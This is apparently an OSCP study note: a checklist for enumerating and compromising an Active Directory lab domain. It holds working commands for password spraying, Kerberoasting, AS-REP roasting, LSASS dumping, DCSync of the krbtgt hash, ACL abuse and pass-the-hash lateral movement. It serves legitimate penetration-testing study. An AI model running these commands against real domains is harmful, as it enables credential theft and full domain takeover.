---
aliases: [AD Checklist, Active Directory Checklist, AD Enumeration Checklist]
tags: [oscp, ad, checklist, enumeration]
---
# AD Enumeration Checklist

> One page, to run on the AD set. Tick each box, note the finding, move on. Exploitation is in [[OSCP/TTP/🗄️ Active Directory/Playbook|Playbook]].

## How to use

```text
1. The AD set is 40 points: 10 + 10 + 20. Every machine must fall.
2. You already have credentials. Do not hunt for the first password.
3. Save every output — the shell truncates, and you will re-read it.
4. One finding is enough: stop enumerating, go exploit, come back later.
5. Time-box: 20–30 minutes per host.
```

> The initial credentials are **domain** credentials. LDAP, SMB and Kerberos accept them on the DC directly: you do not need a shell on any host to enumerate the domain.

## 0. The 60-second check

```shell
nxc smb <dc> -u <user> -p '<pass>' -d <domain>
nxc smb <range> -u <user> -p '<pass>' -d <domain>
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --pass-pol
```

> Three commands: is the credential valid, where is it local admin (`Pwn3d!`), and what is the lockout policy before you spray anything.

| Output | Meaning | Go to |
| --- | --- | --- |
| `[+] domain\user:pass` | valid credential | §2 |
| `(Pwn3d!)` | local admin on that host | §7 |
| `Account Lockout Threshold: 3` | at most 2 spray attempts | §5 |
| `STATUS_LOGON_FAILURE` on all | wrong domain format | §9 |

## 1. Network recon

```shell
sudo nmap -Pn -p- --min-rate 2000 -oA recon/ad-tcp <range>
sudo nmap -Pn -p 88,135,139,389,445,464,593,636,3268,3269,3389,5985,5986 -sC -sV -oA recon/ad-services <range>
```

- [ ] `-Pn` used — AD hosts often drop ICMP
- [ ] Every host in the range accounted for
- [ ] Port 88 = Kerberos, 389/636 = LDAP, 445 = SMB, 5985 = WinRM, 3389 = RDP
- [ ] Which host is the DC — 88 + 389 + 445 on the same box
- [ ] Any host with 5985 open → WinRM candidate

```shell
nxc smb <range> -u <user> -p '<pass>' -d <domain>
```

- [ ] Every host that answers listed with its OS and domain
- [ ] `(Pwn3d!)` marked — that is your first lateral move

> If a host does not answer SMB, it may still be alive: try WinRM (5985) and RDP (3389) before writing it off.

## 2. Domain enumeration

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --users --groups --computers --pass-pol
```

> One command for the whole domain picture. This is the step that replaces most manual enumeration.

- [ ] Users listed, with descriptions
- [ ] Groups listed, including nested
- [ ] Computers listed
- [ ] Password policy noted — lockout threshold and duration
- [ ] `--users-export users.txt` written for spraying

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --groups "Domain Admins"
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --groups "Enterprise Admins"
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --groups "Backup Operators"
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --groups "Remote Management Users"
```

- [ ] Who is Domain Admin
- [ ] Who is Enterprise Admin (only exists in a multi-domain forest)
- [ ] Who is in Backup Operators → `SeBackupPrivilege` at next logon
- [ ] Who can WinRM → `Remote Management Users`

```shell
impacket-GetADUsers -all -dc-ip <dc-ip> <domain>/<user>:'<pass>'
```

- [ ] Accounts with `pwdLastSet` very old → password may be the default
- [ ] Accounts that never log in → service accounts, often with an SPN
- [ ] Accounts with a description → check for a password left there

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --query "(objectClass=user)" "sAMAccountName description" | grep -i pass
```

> Passwords in the `description` field are a classic. One grep, ten seconds.

## 3. Shares

```shell
nxc smb <ip> -u <user> -p '<pass>' -d <domain> --shares
nxc smb <ip> -u <user> -p '<pass>' -d <domain> --shares READ,WRITE
```

- [ ] Every host's shares listed
- [ ] `SYSVOL` and `NETLOGON` checked — readable by every domain user
- [ ] Scripts in `SYSVOL` with credentials
- [ ] `spider_plus` run on the interesting hosts

```shell
nxc smb <ip> -u <user> -p '<pass>' -d <domain> -M spider_plus
nxc smb <ip> -u <user> -p '<pass>' -d <domain> -M spider_plus -o DOWNLOAD_FLAG=True
```

> `spider_plus` lists every readable file. `DOWNLOAD_FLAG=True` pulls them. Grep the result for `pass`, `pwd`, `secret`, `connectionString`.

```shell
smbclient //<ip>/<share> -U '<domain>/<user>%<pass>' -c 'recurse ON; ls'
```

> Fallback when NetExec is blocked or the share needs interactive browsing.

## 4. SPNs and roastable accounts

```shell
impacket-GetUserSPNs -dc-ip <dc-ip> <domain>/<user>:'<pass>'
```

- [ ] Accounts with an SPN listed → Kerberoastable
- [ ] Service accounts noted — they are often in privileged groups

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --query "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" "sAMAccountName"
```

- [ ] Accounts with pre-auth disabled → AS-REP roastable
- [ ] `4194304` is `DONT_REQ_PREAUTH`; `65536` is `PASSWD_NOTREQD`

> Both are offline attacks: no lockout risk, no noise on the target. Do them before any spray.

## 5. Password policy and spraying

```shell
nxc smb <dc> -u <user> -p '<pass>' -d <domain> --pass-pol
```

- [ ] Lockout threshold read **before** any spray
- [ ] Lockout duration and reset counter noted
- [ ] Attempts planned: threshold − 1, never more

```shell
nxc smb <dc> -u users.txt -p '<password>' -d <domain> --continue-on-success
```

- [ ] One password against many users — never the reverse
- [ ] `--continue-on-success` used, otherwise it stops at the first hit
- [ ] Spray repeated after **every** new credential

> Re-spraying is the strongest multiplier in the exam: one new password often opens three hosts you already scanned.

## 6. BloodHound

```shell
bloodhound-python -d <domain> -u <user> -p '<pass>' -ns <dc-ip> -c All --zip
```

- [ ] `-ns` points at the **DC**, not the target — a wrong `-ns` gives an empty graph
- [ ] ZIP uploaded to BloodHound
- [ ] **Your user marked as Owned**
- [ ] **Every host where you are local admin marked as Owned**
- [ ] Query run: *Shortest Paths to Domain Admins*

> Without Owned marks the graph shows no routes. This is the single most common BloodHound mistake.

```shell
nxc smb <ip> -u <user> -p '<pass>' --sessions
```

- [ ] Sessions on every host where you have credentials
- [ ] A Domain Admin session on a workstation → dump LSASS there

> In BloodHound the same data is the `HasSession` edge.

## 7. ACL edges

```shell
impacket-dacledit -action read -target <object> -principal <user> -dc-ip <dc-ip> <domain>/<user>:'<pass>'
```

- [ ] DACL of every object you own or can write to
- [ ] ACEs translated from SID to name before judging them

| Edge | What it gives | Note |
| --- | --- | --- |
| `GenericAll` on a user | full control | targeted Kerberoast or password reset |
| `GenericAll` on a computer | full control | read LAPS, or [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/RBCD\|RBCD]] |
| `GenericWrite` on a user | edit attributes | set an SPN, then roast |
| `ForceChangePassword` | reset without the old one | `net user <user> <pass> /domain` |
| `WriteOwner` | take ownership | then `WriteDACL` |
| `WriteDACL` | edit the ACEs | grant yourself DCSync |
| `GenericAll` / `WriteDACL` / `WriteOwner` on a **GPO** | edit the GPO | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/GPO Abuse\|GPO Abuse]] — SYSTEM on every linked host |
| `WriteGPLink` on an OU or the domain | link a GPO you control | needs a GPO you can edit |
| `AddMember` | add to a group | re-login for the new token |
| `ReadLAPSPassword` | local admin password | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LAPS\|LAPS]] |
| `AllowedToAct` | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/RBCD\|RBCD]] | write on the computer + an account with an SPN |
| `AdminTo` | local admin | dump LSASS, move again |
| `CanPSRemote` | WinRM | `evil-winrm` |
| `CanRDP` | RDP | needs the password, not just the edge |

> BloodHound shows the edge, not the command. Each row maps to a note in [[OSCP/TTP/🗄️ Active Directory/Playbook|Playbook]] Step 3.

## 8. Credential access

```shell
impacket-GetUserSPNs -request -dc-ip <dc-ip> <domain>/<user>:'<pass>' -outputfile kerb.hash
hashcat -m 13100 kerb.hash <wordlist> -r <rule>
```

- [ ] `-request` used — without it you only get the SPN list
- [ ] `-m 13100` for Kerberoast

```shell
impacket-GetNPUsers -dc-ip <dc-ip> -request -usersfile users.txt -outputfile asrep.hash <domain>/
hashcat -m 18200 asrep.hash <wordlist> -r <rule>
```

- [ ] Trailing slash on `<domain>/` and no username — that form needs no credentials
- [ ] `-m 18200` for AS-REP

```shell
nxc smb <ip> -u <user> -p '<pass>' -M lsassy
```

- [ ] LSASS dumped on every host where you are local admin
- [ ] New hashes added to the credential table
- [ ] `nxc smb <range>` re-run with each new hash

```shell
impacket-secretsdump -just-dc-user krbtgt <domain>/<user>:'<pass>'@<dc-ip>
```

- [ ] DCSync rights confirmed before trying
- [ ] `krbtgt` hash obtained → Golden Ticket possible
- [ ] Administrator hash obtained → log in to the DC

> Hashcat modes: `13100` Kerberoast, `18200` AS-REP, `1000` NTLM, `1800` sha512crypt.

## 9. Kerberos prerequisites

```shell
sudo rdate -n <dc-ip>
date -u
```

- [ ] Clock difference under 5 minutes — otherwise `KRB_AP_ERR_SKEW`
- [ ] DC hostname resolvable: `echo "<dc-ip> <dc>.<domain>" | sudo tee -a /etc/hosts`

```shell
impacket-getTGT <domain>/<user>:'<pass>' -dc-ip <dc-ip>
export KRB5CCNAME=<user>.ccache
```

- [ ] `KRB5CCNAME` exported — `-k -no-pass` reads the ticket from it
- [ ] Target written as a **hostname**, not an IP — with an IP, Impacket falls back to NTLM and ignores the ticket

> Kerberos authenticates the hostname. This is the second most common AD mistake after the BloodHound Owned marks.

## 10. Lateral movement readiness

| Have | Use |
| --- | --- |
| Password + WinRM open | `evil-winrm -i <ip> -u <user> -p '<pass>'` |
| Password + local admin | `impacket-psexec <domain>/<user>:'<pass>'@<ip>` |
| NTLM hash + local admin | `impacket-wmiexec -hashes :<hash> <domain>/<user>@<ip>` |
| TGT / TGS | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket\|Pass The Ticket]] |
| Kerberos only | `impacket-psexec -k -no-pass <domain>/<user>@<host>` |
| PsExec blocked | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Scheduled Tasks & Services\|Scheduled Tasks & Services]] |
| RDP open | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/RDP\|RDP]] |

- [ ] For each host: which transport is open (445, 5985, 3389)
- [ ] For each credential: where it is admin
- [ ] `impacket-wmiexec` tried when `psexec` is blocked by AV

## 11. Beyond the course

The exam is a floor, not a ceiling. Everything below is real AD attack surface: it shows up in labs, in PG boxes and in real engagements. Learn it, and use it when the path is there — the only rule is that it must be a path BloodHound or the ACLs actually show.

```text
Always worth checking     Kerberoast, AS-REP, spraying, ACL abuse, DCSync,
                          LSASS, Pass the Hash, Pass the Ticket, Golden Ticket,
                          NTLM Relay, LAPS, Shadow Copies, WinRM/WMI/RDP/DCOM
Common in labs and PG     GPO abuse, gPLink poisoning, ADCS (ESC1–ESC8),
                          Shadow Credentials, RBCD, delegation abuse
Deeper / noisier          CSE abuse, SYSVOL cpassword, GPOddity, OUned,
                          ADIDNS, certificate templates with weak flags
```

| Technique | Note |
| --- | --- |
| GPO abuse, gPLink poisoning | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/GPO Abuse\|GPO Abuse]] |
| ADCS, Shadow Credentials | `certipy find -vulnerable`, then ESC1–ESC8 |
| RBCD, delegation | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/RBCD\|RBCD]] — `AllowedToAct`, `msDS-AllowedToDelegateTo` |

```shell
certipy find -u <user>@<domain> -p '<pass>' -dc-ip <dc-ip> -vulnerable
```

> Run `certipy find` on every domain, not only as a last resort: a single misconfigured template is a Domain Admin in one request. Same for GPO edges — check them in the first pass, not after everything else fails.

> The AD set is 40 points and every machine must fall. A DC alone is not enough: the two member servers carry their own flags.

## Findings summary

| Found | Next |
| --- | --- |
| `(Pwn3d!)` on a host | dump LSASS, then move again |
| Account with an SPN | [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting\|Kerberoasting]] |
| Pre-auth disabled | [[OSCP/TTP/🗄️ Active Directory/Credential Access/AS-REP Roasting\|AS-REP Roasting]] |
| `GenericAll` / `GenericWrite` | targeted Kerberoast, password reset |
| `ForceChangePassword` | `net user <user> <pass> /domain` |
| `WriteDACL` | grant yourself DCSync |
| `AllowedToAct` on a computer | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/RBCD\|RBCD]] — machine account + `rbcd -action write` |
| GPO you can write to | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/GPO Abuse\|GPO Abuse]] — check `gPLink` first |
| `ReadLAPSPassword` | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LAPS\|LAPS]] |
| Credentials in a share | reuse, then re-run `nxc smb <range>` |
| Domain Admin session on a host | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] dump |
| DCSync rights | [[OSCP/TTP/🗄️ Active Directory/Credential Access/DCSync\|DCSync]] |
| `krbtgt` hash | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket\|Golden Ticket]] |
| Nothing found | re-read BloodHound, check the Owned marks |

## Next

| Situation | Go to |
| --- | --- |
| Found something | [[OSCP/TTP/🗄️ Active Directory/Playbook\|Playbook]] |
| Need the commands | [[OSCP/TTP/🗄️ Active Directory/Enumeration/Index\|Enumeration]] |
| Need the theory | [[OSCP/TTP/🗄️ Active Directory/Credential Access/Notes Theory\|Notes Theory]] |
| Need to reach an internal subnet | [[OSCP/TTP/🔀 Lateral Movement/Checklist\|Pivoting Checklist]] |
| Windows host, local privesc | [[OSCP/TTP/🔐 Post-exploitation/Privilege Escalation/Windows/Checklist\|Windows Checklist]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Playbook|Playbook]] — the procedure
- [[OSCP/TTP/🗄️ Active Directory/Index|Index]] — the router
- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Index|Enumeration]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Notes Theory|Notes Theory]]
- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/Bloodhound|Bloodhound]]
- [[OSCP/TTP/Conventions|Conventions]]

## Seen in

- **DC02** (Challenge Lab 2 - Relia) — Kerberoasting with `impacket-GetUserSPNs -request` against `relia.com/jim`, TGS for `iis_service` (`http/webby.relia.com`), cracked offline. [[OSCP/Challange Labs/Challange 2 - Relia/Penetration Test/Internal/172.16.X.6  DC02/Kerberoasting|Kerberoasting]]
